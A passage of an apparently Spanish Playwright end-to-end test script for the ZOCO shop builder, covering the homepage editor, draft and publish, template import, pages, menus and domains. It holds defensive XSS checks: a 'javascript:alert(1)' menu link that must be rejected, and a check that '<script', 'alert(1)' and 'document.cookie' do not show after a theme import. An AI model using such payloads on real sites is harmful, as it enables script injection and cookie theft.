    # El constructor visual: la portada sección a sección, colores y letras, viendo la tienda al lado. Borrador, publicar y descartar.
    estrecho = ancho < 900
    publico = lambda: _tema_publico(fuera, tienda)
    marco = pag.frame_locator(".cv-lienzo iframe")
    async def situacion(*textos):
        await pag.wait_for_timeout(150)
        await pag.wait_for_function("() => { const t = document.querySelector('.cv-titulo .pildora')?.textContent ?? ''; return t !== '' && !t.startsWith('Guardando'); }", timeout=15000)
        dice = await pag.inner_text(".cv-titulo .pildora")
        return any(t in dice for t in textos)
    borrador = lambda: situacion("Borrador: cambios sin publicar", "Sin publicar")
    al_dia = lambda: situacion("Sin cambios pendientes", "Todo publicado")
    por_corregir = lambda: situacion("Hay algo que corregir", "Algo que corregir")
    async def a_la_lista():
        if estrecho and await pag.locator(".cv-cab-sec").count(): await pag.click(".cv-cab-sec >> [aria-label='Volver a la lista de secciones']")
    async def elegir(nombre):
        await a_la_lista()
        fila = pag.locator(".cv-fila", has=pag.locator(".cv-nombre", has_text=nombre)).first
        if "elegida" not in (await fila.get_attribute("class") or ""): await fila.locator(".cv-nombre").click()
        await pag.wait_for_selector(".cv-form")
    async def nombres():
        await a_la_lista()
        return [" ".join(x.split()) for x in await pag.locator(".cv-lista .cv-nombre > span:not(.pildora)").all_inner_texts()]
    async def mover(nombre, sentido):
        await elegir(nombre)
        await pag.click(f".cv-cab-sec >> [aria-label='{sentido} la sección']" if estrecho else f".cv-pie-sec >> text={sentido}")
    orden_en_tienda = lambda: marco.locator("#contenido > [data-id]").evaluate_all("xs => xs.filter((x) => x.getBoundingClientRect().height > 2).map((x) => x.dataset.id)")

    await pag.click("text=Abrir el constructor"); await pag.wait_for_url(re.compile(r"/constructor$"))
    await marco.locator("h1").wait_for(timeout=30000); await pag.wait_for_selector(".cv-espera", state="detached")
    comprobar((await nombres())[:3] == ["Aviso de envíos", "Portada", "Presentación"] and len(await nombres()) == 6 and await al_dia() and await pag.locator(".cv-acciones .btn.principal").is_disabled(),
              "El constructor abre con la portada de la plantilla, sin nada que publicar", ancho)
    await medir(pag, ancho, "constructor")
    # La cabecera de la tienda aguanta un nombre larguísimo (o un logo ancho) sin que se meta debajo del menú ni de los iconos.
    cabecera_bien = lambda: marco.locator(".cab").evaluate("""(cab) => { const r = (e) => e.getBoundingClientRect(), m = r(cab.querySelector('.marca'));
      const otros = [...cab.querySelectorAll('.izq svg, .izq nav.principal a, .iconos a')].map(r).filter((x) => x.width > 0 && x.height > 0);
      return otros.length > 0 && otros.every((x) => x.right <= m.left + 1 || x.left >= m.right - 1); }""")
    comprobar(await cabecera_bien(), "En la tienda, el nombre no se monta sobre el menú ni sobre los iconos", ancho)

    # Cambiar el titular: se guarda solo como borrador y la tienda de al lado lo enseña; el público, no.
    await elegir("Portada")
    await pag.fill(".cv-form input[id$='-titular']", "Recambios para rodar más lejos")
    comprobar(await borrador(), "Un cambio se guarda solo y queda como borrador", ancho)
    await marco.locator("h1", has_text="Recambios para rodar más lejos").wait_for(timeout=15000)
    comprobar("inicio" not in (await publico())["tokens"], "El público no ve el borrador", ancho)
    await pag.click(".cv-form .cv-seg >> text=Izquierda")
    await marco.locator(".heroe.foto-izquierda").wait_for(timeout=15000)
    comprobar(await marco.locator(".marca-constructor span").inner_text() == "Portada", "La sección que se cambia va enmarcada en la tienda, con su nombre", ancho)
    await medir(pag, ancho, "constructor-portada")

    # Añadir «Texto con foto»: sin terminar no se guarda; terminada, sale debajo de la que estaba elegida.
    await a_la_lista()
    await pag.click("text=Añadir sección"); await pag.wait_for_selector(".hoja .cv-tipos")
    comprobar(await pag.locator(".hoja .cv-tipos li").count() == 4 and "Portada" not in await pag.inner_text(".hoja .cv-tipos"), "Se pueden añadir cuatro tipos; los que solo van una vez y ya están no se ofrecen", ancho)
    await medir(pag, ancho, "constructor-hoja-anadir", completa=False)
    await pag.click(".hoja .cv-tipos >> text=Texto con foto"); await pag.wait_for_selector(".cv-form .alerta.aviso")
    comprobar("Sin terminar: falta el título y el texto" in await pag.inner_text(".cv-form"), "Una sección sin terminar dice lo que le falta", ancho)
    await medir(pag, ancho, "constructor-sin-terminar")
    await pag.fill(".cv-form input[id$='-titulo']", "Nuestro taller"); await pag.fill(".cv-form textarea[id$='-texto']", "Cosemos cada pieza a mano, sin prisas.\n\nVen a vernos cuando quieras.")
    await marco.locator(".texto-y-foto h2", has_text="Nuestro taller").wait_for(timeout=15000)
    # En ordenador se pone debajo de la que estaba elegida (la portada); en el móvil, donde no hay ninguna elegida al añadir, al final.
    orden = await orden_en_tienda()
    comprobar(orden[-1 if estrecho else 1] == "texto-y-foto-1", "Terminada, sale en la tienda: debajo de la portada en ordenador, al final en el móvil", ancho)
    # El botón: texto y adónde lleva. Una dirección mal escrita se dice en su campo y no deja publicar.
    await pag.fill(".cv-form input[id$='-boton']", "Conócenos"); await pag.wait_for_selector(".cv-form select[id$='-destino']")
    await pag.select_option(".cv-form select[id$='-destino']", "otra"); await pag.wait_for_selector(".cv-form input[id$='-enlace']")
    comprobar(await por_corregir() and "Tiene que empezar por https://" in await pag.inner_text(".cv-form") and await pag.locator(".cv-acciones .btn.principal").is_disabled(), "Una dirección a medias se rechaza en su campo y no deja publicar", ancho)
    await medir(pag, ancho, "constructor-error")
    await pag.fill(".cv-form input[id$='-enlace']", "https://ejemplo.es/taller")
    comprobar(await borrador(), "Corregida, se guarda", ancho)
    await pag.locator(".cv-form input[type=file]").set_input_files(str(ARCHIVOS / "maillot-frontal.jpg")); await pag.wait_for_selector(".cv-form .ajuste-foto img")
    await marco.locator(".texto-y-foto.con-foto img").wait_for(timeout=15000)
    # La foto todavía es de un borrador: se ve porque la página del constructor la pide con su clave.
    cargada = await marco.locator(".texto-y-foto.con-foto img").evaluate("async (i) => { i.loading = 'eager'; for (let n = 0; n < 80 && !(i.complete && i.naturalWidth > 0); n++) await new Promise((r) => setTimeout(r, 100)); return i.naturalWidth > 0; }")
    comprobar(cargada and await marco.locator(".texto-y-foto a.boton").get_attribute("href") == "https://ejemplo.es/taller", "La foto subida (se ve de verdad, aunque aún es de un borrador) y el botón salen en la tienda", ancho)

    # Mover y ocultar.
    if estrecho:
        for _ in range(3): await mover("Nuestro taller", "Subir")
    else:
        await mover("Nuestro taller", "Bajar")
    comprobar((await nombres())[1:4] == ["Portada", "Presentación", "Nuestro taller"], "Subir o bajar una sección la cambia de sitio en la lista", ancho)
    await a_la_lista()
    await pag.click("[aria-label='Ocultar «Presentación»']")
    await borrador()
    await marco.locator("#contenido > [data-id='presentacion']").wait_for(state="detached", timeout=15000)
    comprobar((await orden_en_tienda())[:2] == ["portada", "texto-y-foto-1"], "En la tienda, la oculta no sale y el taller queda donde se ha puesto", ancho)
    if not estrecho:
        if await pag.locator(".cv-fila.elegida").count(): await pag.click(".cv-fila.elegida .cv-nombre")  # con el formulario recogido, la lista entera cabe a la vista
        desde, hasta = await pag.locator(".cv-fila", has_text="Promesas").bounding_box(), await pag.locator(".cv-fila", has_text="Portada").first.bounding_box()
        await pag.mouse.move(desde["x"] + 14, desde["y"] + 22); await pag.mouse.down()
        await pag.mouse.move(desde["x"] + 30, desde["y"] + 10, steps=4); await pag.mouse.move(hasta["x"] + 100, hasta["y"] + 38, steps=10); await pag.wait_for_timeout(150)
        await pag.mouse.move(hasta["x"] + 101, hasta["y"] + 38); await pag.wait_for_timeout(150)
        await medir(pag, ancho, "constructor-arrastrando", completa=False)
        await pag.mouse.up(); await pag.wait_for_timeout(200)
        comprobar((await nombres())[1:3] == ["Portada", "Promesas"], "Arrastrar una sección la deja donde se suelta", ancho)
        await mover("Promesas", "Bajar"); await mover("Promesas", "Bajar"); await mover("Promesas", "Bajar"); await mover("Promesas", "Bajar")
    comprobar((await nombres())[-1] == "Promesas", "Promesas queda al final", ancho)

    # Tocar una sección en la tienda la elige en el panel.
    await a_la_lista()
    await marco.locator("#contenido > [data-id='texto-y-foto-1'] h2").click()
    await pag.wait_for_selector("#s-texto-y-foto-1-titulo")
    comprobar(await pag.input_value("#s-texto-y-foto-1-titulo") == "Nuestro taller" and (estrecho or "Nuestro taller" in await pag.locator(".cv-fila.elegida .cv-nombre").inner_text()), "Tocar una sección en la tienda abre su formulario", ancho)
    await elegir("Lo más querido")
    await pag.select_option("#s-destacados-cantidad", "3")
    comprobar(await borrador(), "Cuántos productos se enseñan también se guarda", ancho)

    # Colores y letras.
    await pag.click(".cv-pestanas >> text=Estilo"); await pag.wait_for_selector("#cv-acento")
    await pag.fill("#cv-acento", "#FFE14D")
    comprobar(await por_corregir() and "no se lee bien con letra blanca" in await pag.inner_text(".cv-estilo"), "Un color de acento que no se lee se rechaza en su campo", ancho)
    await pag.fill("#cv-acento", "#1F5C4A"); await pag.select_option("#cv-titulos", "DM Serif Display")
    await pag.locator(".cv-estilo input[type=file]").set_input_files(str(ARCHIVOS / "logo.png")); await pag.wait_for_selector(".cv-estilo .ajuste-foto img.logo")
    comprobar(await borrador(), "El color, la letra y el logo se guardan", ancho)
    await marco.locator(".raiz[style*='DM Serif Display']").wait_for(timeout=15000)
    await marco.locator(".cab .marca.con-logo img").wait_for(timeout=15000)
    comprobar(await cabecera_bien(), "Con el logo puesto, tampoco se monta sobre nada", ancho)
    await medir(pag, ancho, "constructor-colores")

    # Los botones de toda la tienda: colores, esquinas, grosor del borde y solo borde. Cada cosa se ve al momento en la tienda de al lado.
    boton = lambda: marco.locator("#contenido .boton").first.evaluate("(b) => { const s = getComputedStyle(b); return { radio: parseFloat(s.borderTopLeftRadius), fondo: s.backgroundColor, borde: s.borderTopWidth, letra: s.color }; }")
    async def tocar_boton(grupo, opcion):
        b = pag.locator(f".cv-grupo .cv-seg[aria-label='{grupo}'] button", has_text=opcion); await b.scroll_into_view_if_needed(); await b.click()
    async def hasta(condicion):
        for _ in range(60):
            if condicion(await boton()): return True
            await pag.wait_for_timeout(250)
        return False
    await pag.locator(".cv-grupo legend", has_text="Botones").scroll_into_view_if_needed()
    await tocar_boton("Estilo", "Relleno")
    await pag.fill("#cv-boton-fondo", "#F2E9C8"); await pag.fill("#cv-boton-texto", "#FFFFFF")
    async def dice_en_el_grupo(texto):
        """El aviso de un campo llega un instante después de que el borrador diga que hay algo por corregir: se espera a que salga."""
        for _ in range(24):
            if any(texto in t for t in await pag.locator(".cv-grupo").all_inner_texts()): return True
            await pag.wait_for_timeout(250)
        return False
    comprobar(await por_corregir() and await dice_en_el_grupo("no se lee bien sobre ese color de botón"), "Una letra que no se lee sobre el botón se rechaza en su campo", ancho)
    await pag.fill("#cv-boton-fondo", "#1F5C4A")
    await tocar_boton("Esquinas", "Píldora"); await tocar_boton("Grosor del borde", "Medio")
    comprobar(await hasta(lambda b: b["radio"] >= 22 and b["borde"] == "2px" and b["fondo"] == "rgb(31, 92, 74)" and b["letra"] == "rgb(255, 255, 255)") and await borrador(),
              "Los botones: el color, las esquinas y el grosor del borde se ven al momento en la tienda", ancho)
    await tocar_boton("Estilo", "Solo borde")
    comprobar(await hasta(lambda b: b["fondo"] == "rgba(0, 0, 0, 0)" and b["letra"] == "rgb(31, 92, 74)") and await pag.locator("#cv-boton-texto").count() == 0 and await borrador(),
              "Solo borde: el botón pierde el relleno y lleva su color en el borde y en la letra", ancho)
    a_la_vista = await marco.locator("#contenido .boton").first.evaluate("(b) => { const r = b.getBoundingClientRect(); return r.top >= 0 && r.bottom <= window.innerHeight; }")
    comprobar(a_la_vista, "Mientras se cambian los botones, en la tienda de al lado hay uno a la vista", ancho)
    await medir(pag, ancho, "constructor-botones")

    # Las animaciones, zona por zona: se ponen al momento en la tienda de al lado, que enseña una muestra.
    animaciones = pag.locator(".cv-grupo", has=pag.locator("legend", has_text="Animaciones"))
    async def animar(zona, opcion):
        b = animaciones.locator(f".cv-seg[aria-label='{zona}'] button", has_text=opcion); await b.scroll_into_view_if_needed(); await b.click()
    await animaciones.locator("legend").scroll_into_view_if_needed()
    await animar("Botones", "Crece"); await animar("Secciones al bajar", "Aparecen")
    await pag.locator("#cv-anim-cesta").scroll_into_view_if_needed(); await pag.select_option("#cv-anim-cesta", "deslizante"); await pag.wait_for_timeout(700)
    puesto = await marco.locator(".raiz").evaluate("(r) => [r.dataset.animBotones, r.dataset.animFotos, r.dataset.animSecciones].join()")
    comprobar(puesto == "crecer,acercar,aparecer" and await marco.locator("dialog.cesta-lado").evaluate("(d) => d.open") and await borrador(), f"Las animaciones elegidas se ponen al momento y la cesta de al lado se abre de muestra: {puesto}", ancho)
    await medir(pag, ancho, "constructor-animaciones")
    await pag.wait_for_timeout(3300)
    comprobar(not await marco.locator("dialog.cesta-lado").evaluate("(d) => d.open") and await marco.locator("#contenido > [data-id]:not(.visto)").evaluate_all("xs => xs.filter((x) => { const r = x.getBoundingClientRect(); return r.height > 2 && r.top < innerHeight * .8 && r.bottom > 0; }).length") == 0,
              "La muestra de la cesta se cierra sola y ninguna sección a la vista se queda escondida", ancho)

    if not estrecho:
        # «Vista previa» abre la tienda en otra pestaña, con los cambios sin publicar.
        async with pag.expect_popup() as abierta:
            await pag.click(".cv-previa")
        otra = await abierta.value
        await otra.wait_for_url(re.compile(r"/[0-9a-f-]{36}$"), timeout=20000); await otra.wait_for_load_state("networkidle")
        origen = "/".join((await pag.locator(".cv-lienzo iframe").get_attribute("src")).split("/")[:3])
        comprobar(otra.url.startswith(origen + "/") and "cambios sin publicar" in await otra.inner_text(".vista-previa") and await otra.locator(".texto-y-foto h2", has_text="Nuestro taller").count() == 1,
                  "«Vista previa» abre la tienda en otra pestaña con los cambios sin publicar", ancho)
        await otra.close()

    # Publicar.
    await pag.click(".cv-acciones .btn.principal"); await pag.wait_for_selector(".hoja")
    comprobar("El público verá la tienda así en cuanto publiques" in await pag.inner_text(".hoja"), "Antes de publicar se dice qué pasa", ancho)
    await medir(pag, ancho, "constructor-hoja-publicar", completa=False)
    await pag.click(".hoja .btn.principal"); await pag.wait_for_selector(".hoja", state="detached")
    p = await publico()
    comprobar(await al_dia() and p["tokens"]["inicio"][0]["props"]["titular"] == "Recambios para rodar más lejos" and p["tokens"]["acento"] == "#1F5C4A" and p["tokens"]["letras"]["titulos"] == "DM Serif Display"
              and p["images"]["logo"] is not None and [x["id"] for x in p["tokens"]["inicio"] if x["visible"]][-1] == "promesa"
              and p["tokens"].get("botones") == {"forma": "pildora", "estilo": "borde", "grosor": 2, "fondo": "#1F5C4A", "texto": "#FFFFFF"}
              and p["tokens"].get("animaciones") == {"botones": "crecer", "secciones": "aparecer", "cesta": "deslizante"}, "Publicado, el público ve la portada nueva, el color, la letra, el logo, los botones y las animaciones", ancho)

    # Descartar: un cambio más, y se vuelve a lo publicado.
    await pag.click(".cv-pestanas >> text=Secciones"); await elegir("Portada")
    await pag.fill(".cv-form input[id$='-titular']", "Esto no se va a publicar")
    await borrador()
    await pag.click("[aria-label='Descartar los cambios sin publicar']"); await pag.wait_for_selector(".hoja")
    await medir(pag, ancho, "constructor-hoja-descartar", completa=False)
    await pag.click(".hoja .btn.principal"); await pag.wait_for_selector(".hoja", state="detached")
    await elegir("Portada")
    comprobar(await al_dia() and await pag.input_value(".cv-form input[id$='-titular']") == "Recambios para rodar más lejos", "Descartar vuelve a lo publicado", ancho)
    await pag.reload(wait_until="networkidle"); await marco.locator("h1", has_text="Recambios para rodar más lejos").wait_for(timeout=30000)
    comprobar("Nuestro taller" in await nombres() and await al_dia(), "Al volver a entrar, todo sigue como se publicó", ancho)
    if estrecho:
        await pag.click(".cv-plegar"); await pag.wait_for_timeout(200)
        comprobar(await pag.locator(".cv-cuerpo").is_hidden(), "En el móvil, el panel se recoge para ver más tienda", ancho)
        await medir(pag, ancho, "constructor-recogido")
        await pag.click(".cv-plegar")
    await pag.click(".cv-salir"); await pag.wait_for_url(re.compile(r"/aspecto$"))
    comprobar(await sale("Portada, colores y letras", "Abrir el constructor") and await pag.locator(".pildora", has_text="Hay cambios sin publicar").count() == 0, "Salir vuelve al aspecto de la tienda, sin cambios pendientes", ancho)
    await medir(pag, ancho, "tienda-aspecto-ajustado")
    # La biblioteca de plantillas: guardar el aspecto de la tienda con nombre, verlo en la lista y en su ficha, ponerlo en la tienda sin
    # activarlo, mirarlo con la vista previa, importar un tema en ZIP y borrar. Al terminar, la tienda queda como estaba.
    await pag.goto(BASE + "/plantillas", wait_until="networkidle")
    if await pag.locator("text=Tu biblioteca está vacía").count() == 1:
        comprobar(await sale("Tu biblioteca está vacía", "De serie", "Lujo sereno", "Alegre y de barrio") and await pag.locator(".eleccion img").count() == 8, "Plantillas, sin ninguna propia: lo explica y enseña las ocho de serie", ancho)
        await medir(pag, ancho, "plantillas-vacia")
    mia = f"Aspecto de la tienda {ancho}"
    await pag.goto(f"{BASE}/tiendas/{tienda}/aspecto", wait_until="networkidle")
    await pag.click("text=Guardar como plantilla"); await pag.wait_for_selector(".hoja")
    comprobar(await sale_en_hoja("Guardar en tu biblioteca", "Las fotos y el logotipo se quedan en esta tienda"), "Guardar el aspecto de una tienda en la biblioteca dice qué se guarda y qué no", ancho)
    await medir(pag, ancho, "hoja-guardar-plantilla", completa=False)
    await pag.fill("#plantilla-nombre", mia); await pag.click(".hoja button[type=submit]"); await aviso("Guardada en tu biblioteca")
    await pag.goto(BASE + "/plantillas", wait_until="networkidle")
    comprobar(await sale("Tus plantillas", mia, "Parte de «Lujo sereno» · versión 1"), "La plantilla guardada sale en la biblioteca con la plantilla de serie de la que parte", ancho)
    await medir(pag, ancho, "plantillas")
    await pag.locator(".eleccion", has_text=mia).locator("a.btn").click(); await pag.wait_for_url(re.compile(r"/plantillas/[0-9a-f-]{36}$")); await pag.wait_for_load_state("networkidle")
    plantilla_id = pag.url.rsplit("/", 1)[1]
    comprobar(await sale(mia, "Cómo es", "Colores", "Letras", "Botones", "Portada", "Dónde se usa", "Todavía no está en ninguna tienda", "Versiones", "Versión 1", "Vigente", "Guardada desde una tienda", "Descargar", "Duplicar", "Borrar la plantilla"),
              "La ficha de una plantilla dice cómo es, dónde se usa y sus versiones", ancho)
    await medir(pag, ancho, "plantilla")
    await pag.click("text=Usar en tiendas"); await pag.wait_for_selector(".hoja")
    comprobar(await sale_en_hoja("Tiendas", "Activarla ya", "No cambia lo que ve el público"), "Usar una plantilla: se eligen las tiendas y, si no se pide, no cambia lo que ve el público", ancho)
    await medir(pag, ancho, "hoja-usar-plantilla-de-biblioteca", completa=False)
    await pag.click(".hoja button[type=submit]")
    comprobar(await sale_en_hoja("Elige al menos una tienda"), "Sin elegir tienda, lo dice", ancho)
    await pag.check(f".hoja input[value='{tienda}']"); await pag.click(".hoja button[type=submit]"); await aviso("Plantilla puesta en las tiendas elegidas")
    comprobar(await sale("Guardada", "Ver cómo queda", "Activar", "Guardar versión") and await pag.locator("text=Todavía no está en ninguna tienda").count() == 0, "Puesta en una tienda, la ficha dice en cuál y que está guardada sin activar", ancho)
    await medir(pag, ancho, "plantilla-en-una-tienda")
    antes_de_ver = await publico()
    su_tema = next(t for t in (await api(pag, "GET", f"/stores/{tienda}/themes"))["datos"]["data"] if t.get("libraryTemplateId") == plantilla_id)
    comprobar(su_tema["isActive"] is False and su_tema["libraryVersion"] == 1 and su_tema["name"] == mia, "El tema de la tienda apunta de qué plantilla salió y qué versión lleva", ancho)
    # «Ver cómo queda»: la tienda con ese tema puesto, solo para quien tiene el enlace. El público sigue viendo el suyo.
    enlace = (await api(pag, "POST", f"/stores/{tienda}/preview-links"))["datos"]["url"]
    mirando = await nav.new_context(viewport={"width": 390, "height": 844}, locale="es-ES"); pm = await mirando.new_page()
    await pm.goto(f"{enlace}?tema={su_tema['id']}", wait_until="networkidle")
    comprobar(f"Así se vería la tienda con el tema «{mia}»" in await pm.inner_text(".vista-previa"), "La vista previa enseña el tema guardado y avisa de cuál es", ancho)
    await pm.goto(enlace, wait_until="networkidle")
    comprobar(mia not in await pm.inner_text(".vista-previa"), "Abrir el enlace sin tema vuelve a enseñar el que ve el público", ancho)
    await mirando.close()
    comprobar(await publico() == antes_de_ver, "Mirar un tema guardado no cambia lo que ve el público", ancho)
    await pag.goto(f"{BASE}/tiendas/{tienda}/aspecto", wait_until="networkidle")
    comprobar(await sale("De tu biblioteca", mia, "Versión 1 · parte de «Lujo sereno»", "Ver cómo queda"), "El aspecto de la tienda lista aparte los temas que vienen de la biblioteca", ancho)
    await medir(pag, ancho, "tienda-aspecto-con-biblioteca")
    # Importar un tema en ZIP: hay que decir que se tiene derecho a usarlo; se convierte y se dice qué se ha traído y qué no.
    await pag.goto(BASE + "/plantillas", wait_until="networkidle")
    await pag.click("button:has-text('Importar')"); await pag.wait_for_selector(".hoja")
    await pag.click(".hoja button[type=submit]")
    comprobar(await sale_en_hoja("Elige el archivo de la plantilla", "Marca que tienes derecho a usar esta plantilla"), "Importar sin archivo o sin decir que se tiene derecho a usarla: lo dice", ancho)
    await medir(pag, ancho, "hoja-importar-plantilla", completa=False)
    await pag.set_input_files("#plantilla-archivo", str(ARCHIVOS / "Tema de cerámica.zip"))
    await pag.check(".hoja input[name=rights]"); await pag.fill("#importar-licencia", "Tema comprado para mi tienda")
    await pag.click(".hoja button[type=submit]"); await pag.wait_for_url(re.compile(r"/plantillas/[0-9a-f-]{36}$"), timeout=30000); await pag.wait_for_load_state("networkidle")
    traido = await sale("Tema de cerámica", "De dónde viene", "Tema de Shopify", "Tema comprado para mi tienda", "Lo que se ha traído", "Playfair Display → DM Serif Display", "Portada: 4 secciones", "Lo que se ha quedado fuera",
                        "2 secciones que ZOCO no tiene: newsletter y video", "no se ejecuta ni se convierte")
    en_pantalla = await pag.inner_text("main")
    comprobar(traido and not any(x in en_pantalla for x in ("<script", "alert(1)", "document.cookie")),
              "El tema importado queda convertido: dice qué se ha traído y qué no, y nada de su código aparece", ancho)
    await medir(pag, ancho, "plantilla-importada")
    async with pag.expect_download() as bajada:
        await pag.click("a:has-text('Descargar')")
    comprobar((await bajada.value).suggested_filename == "tema-de-ceramica.plantilla-zoco.json", "Una plantilla se descarga en un archivo con su nombre", ancho)
    await pag.click("text=Borrar la plantilla"); await pag.wait_for_selector(".hoja")
    comprobar(await sale_en_hoja("¿Borrar «Tema de cerámica»?", "La plantilla y sus versiones se borran"), "Antes de borrar una plantilla se explica qué pasa", ancho)
    await medir(pag, ancho, "hoja-borrar-plantilla", completa=False)
    await pag.click(".hoja .btn.principal"); await pag.wait_for_url(BASE + "/plantillas")
    comprobar(await pag.locator(".eleccion", has_text="Tema de cerámica").count() == 0, "Borrada, deja de salir en la biblioteca", ancho)
    # La tienda vuelve a quedar como estaba: sin el tema de la biblioteca.
    r = await api(pag, "DELETE", f"/stores/{tienda}/themes/{su_tema['id']}")
    comprobar(r["status"] == 204, "El tema guardado de la tienda se puede borrar", ancho)
    # Páginas propias: crear «Sobre nosotros» con su modelo, escribirla, publicarla, cambiarla, volver a una versión y borrarla.
    await pag.goto(f"{BASE}/tiendas/{tienda}/paginas", wait_until="networkidle")
    comprobar(await sale("Aún no hay páginas propias"), "Sin páginas, la lista explica qué saldrá ahí", ancho)
    await medir(pag, ancho, "tienda-paginas-vacia")
    await pag.click("text=Crear página"); await pag.wait_for_selector(".hoja")
    await pag.select_option("#modelo", "nosotros")
    comprobar(await pag.input_value("#title") == "Sobre nosotros", "El modelo trae su título", ancho)
    await medir(pag, ancho, "hoja-crear-pagina", completa=False)
    await pag.click(".hoja .btn.principal"); await aviso("Página creada")
    await pag.wait_for_url(re.compile(r"/paginas/[0-9a-f-]{36}$"))
    await pag.wait_for_selector("#texto-1")
    comprobar(await pag.input_value("#titulo-0") == "Quiénes somos" and await pag.input_value("#titulo-1") == "Cómo trabajamos" and await sale("Borrador", "Es un borrador"), "La página nace como borrador con los apartados del modelo", ancho)
    await pag.click("button:has-text('Publicar')"); await pag.wait_for_selector(".alerta.error")
    comprobar(await sale("Hay algún bloque sin texto"), "Una página con un apartado sin texto no se publica, y se dice por qué", ancho)
    await pag.fill("#texto-0", "Somos un taller pequeño de Albacete.\n\nMontamos cada bici a mano.")
    await pag.fill("#texto-1", "- Respondemos en el día\n- Enviamos desde nuestro taller")
    await pag.click("text=Guardar los cambios"); await aviso("Cambios guardados")
    await pag.wait_for_selector("button:has-text('Guardado')")
    await pag.click("button:has-text('Publicar')"); await aviso("Página publicada")
    comprobar(await sale("Publicada", "El público ve esta página"), "Publicada, el panel lo dice", ancho)
    await medir(pag, ancho, "tienda-pagina-editor")
    slug = (await api(pag, "GET", f"/stores/{tienda}/pages"))["datos"]["data"][0]["slug"]
    r = await fuera.request.get(f"{BASE}/api/v1/storefront/{tienda}/pages/{slug}")
    vista = await r.json()
    comprobar(r.status == 200 and vista["content"]["sections"][0]["props"]["texto"].startswith("Somos un taller") and any(x["slug"] == slug for x in (await (await fuera.request.get(f"{BASE}/api/v1/storefront/{tienda}")).json())["pages"]),
              "El público ve la página y sale en la lista del pie", ancho)
    # Un cambio guardado no se ve hasta publicarlo; volver a la versión anterior.
    await pag.fill("#titulo-1", "Así trabajamos")
    await pag.click("text=Guardar los cambios"); await aviso("Cambios guardados")
    comprobar(await sale("Con cambios sin publicar", "Lo que has guardado después no se ve"), "Un cambio guardado queda sin publicar y se avisa", ancho)
    vista = await (await fuera.request.get(f"{BASE}/api/v1/storefront/{tienda}/pages/{slug}")).json()
    comprobar(vista["content"]["sections"][1]["props"]["titulo"] == "Cómo trabajamos", "El público sigue viendo lo publicado hasta publicar el cambio", ancho)
    await pag.click("button[aria-label='Recuperar la versión 2']"); await pag.wait_for_selector(".hoja")
    await medir(pag, ancho, "hoja-recuperar-version", completa=False)
    await pag.click(".hoja .btn.principal"); await aviso("Recuperada la versión 2")
    comprobar(await pag.input_value("#titulo-1") == "Cómo trabajamos" and await sale("Versión 4", "Recuperada la versión 2", "El público ve esta página"), "Recuperar trae lo publicado como versión nueva, sin cambios pendientes", ancho)
    # La dirección: una que ya existe se rechaza en su campo.
    await pag.fill("#slug", "Quiénes Somos!"); await pag.click("text=Guardar los datos"); await aviso("Datos de la página guardados")
    comprobar(await pag.input_value("#slug") == "quienes-somos", "La dirección se limpia sola (sin tildes ni signos)", ancho)
    await pag.click("text=Borrar esta página"); await pag.wait_for_selector(".hoja")
    await medir(pag, ancho, "hoja-borrar-pagina", completa=False)
    await pag.click(".hoja .btn.principal"); await aviso("Página borrada")
    await pag.wait_for_url(re.compile(r"/paginas$"))
    r = await fuera.request.get(f"{BASE}/api/v1/storefront/{tienda}/pages/quienes-somos")
    comprobar(await sale("Aún no hay páginas propias") and r.status == 404, "Borrada, desaparece de la lista y de la tienda", ancho)
    # Menús: hacer el de arriba con un enlace de la tienda y otro de fuera, ver que la dirección peligrosa se rechaza, y volver al de siempre.
    await pag.goto(f"{BASE}/tiendas/{tienda}/menus", wait_until="networkidle")
    comprobar(await pag.locator(".tarjeta", has_text="El de siempre").count() == 2 and await sale("Menú de arriba", "Menú del pie", "Ahora la tienda enseña sus categorías"), "Sin menús propios, la tienda usa los de siempre y se explica", ancho)
    await medir(pag, ancho, "tienda-menus")
    await pag.locator(".tarjeta", has_text="Menú de arriba").locator("text=Hacer mi menú").click()
    await pag.wait_for_selector("#principal-tipo-0")
    await pag.select_option("#principal-tipo-0", "url"); await pag.fill("#principal-url-0", "/coleccion"); await pag.fill("#principal-texto-0", "Todo")
    await pag.locator(".tarjeta", has_text="Menú de arriba").locator("text=Añadir un enlace").click()
    await pag.select_option("#principal-tipo-1", "url"); await pag.fill("#principal-url-1", "javascript:alert(1)"); await pag.fill("#principal-texto-1", "Instagram")
    await pag.locator(".tarjeta", has_text="Menú de arriba").locator("text=Guardar el menú").click(); await pag.wait_for_selector(".campo .err")
    comprobar(await sale("Tiene que empezar por https://"), "Una dirección que no es segura se rechaza en su campo", ancho)
    await medir(pag, ancho, "tienda-menu-error")
    await pag.fill("#principal-url-1", "https://instagram.com/bicisur")
    await pag.locator(".tarjeta", has_text="Menú de arriba").locator("text=Guardar el menú").click(); await aviso("Menú de arriba guardado")
    await pag.wait_for_function("[...document.querySelectorAll('.tarjeta .pildora')].some((x) => x.textContent === 'Propio')", timeout=10000)
    publico = (await (await fuera.request.get(f"{BASE}/api/v1/storefront/{tienda}")).json())["menus"]
    comprobar([x["label"] for x in publico["principal"]] == ["Todo", "Instagram"] and publico["principal"][1]["url"] == "https://instagram.com/bicisur" and publico["pie"] is None,
              "El público ve el menú propio de arriba, y el del pie sigue el de siempre", ancho)
    comprobar(await pag.locator(".tarjeta", has_text="Menú de arriba").locator(".pildora", has_text="Propio").count() == 1, "Guardado, el menú se marca como propio", ancho)
    await medir(pag, ancho, "tienda-menu-propio")
    await pag.locator(".tarjeta", has_text="Menú de arriba").locator("text=Volver al de siempre").click(); await pag.wait_for_selector(".hoja")
    await medir(pag, ancho, "hoja-volver-menu", completa=False)
    await pag.click(".hoja .btn.principal"); await aviso("Menú de arriba: vuelve el de siempre")
    await pag.wait_for_function("[...document.querySelectorAll('.tarjeta .pildora')].filter((x) => x.textContent === 'El de siempre').length === 2", timeout=10000)
    publico = (await (await fuera.request.get(f"{BASE}/api/v1/storefront/{tienda}")).json())["menus"]
    comprobar(publico["principal"] is None and await pag.locator(".tarjeta", has_text="El de siempre").count() == 2, "Al volver al de siempre, la tienda enseña otra vez sus categorías", ancho)
    # Dominios: añadir uno (lo que no es un dominio se señala), ver los registros para el DNS, intentar comprobarlo y quitarlo.
    await pag.goto(f"{BASE}/tiendas/{tienda}/dominios", wait_until="networkidle")
    comprobar(await sale("Aún no hay dominios propios", "falta que quien instala ZOCO diga adónde deben apuntar"), "Sin dominios lo explica, y avisa de que falta configurar el servidor", ancho)
    await medir(pag, ancho, "tienda-dominios-vacio")
    await pag.click("text=Añadir dominio"); await pag.wait_for_selector(".hoja #hostname")
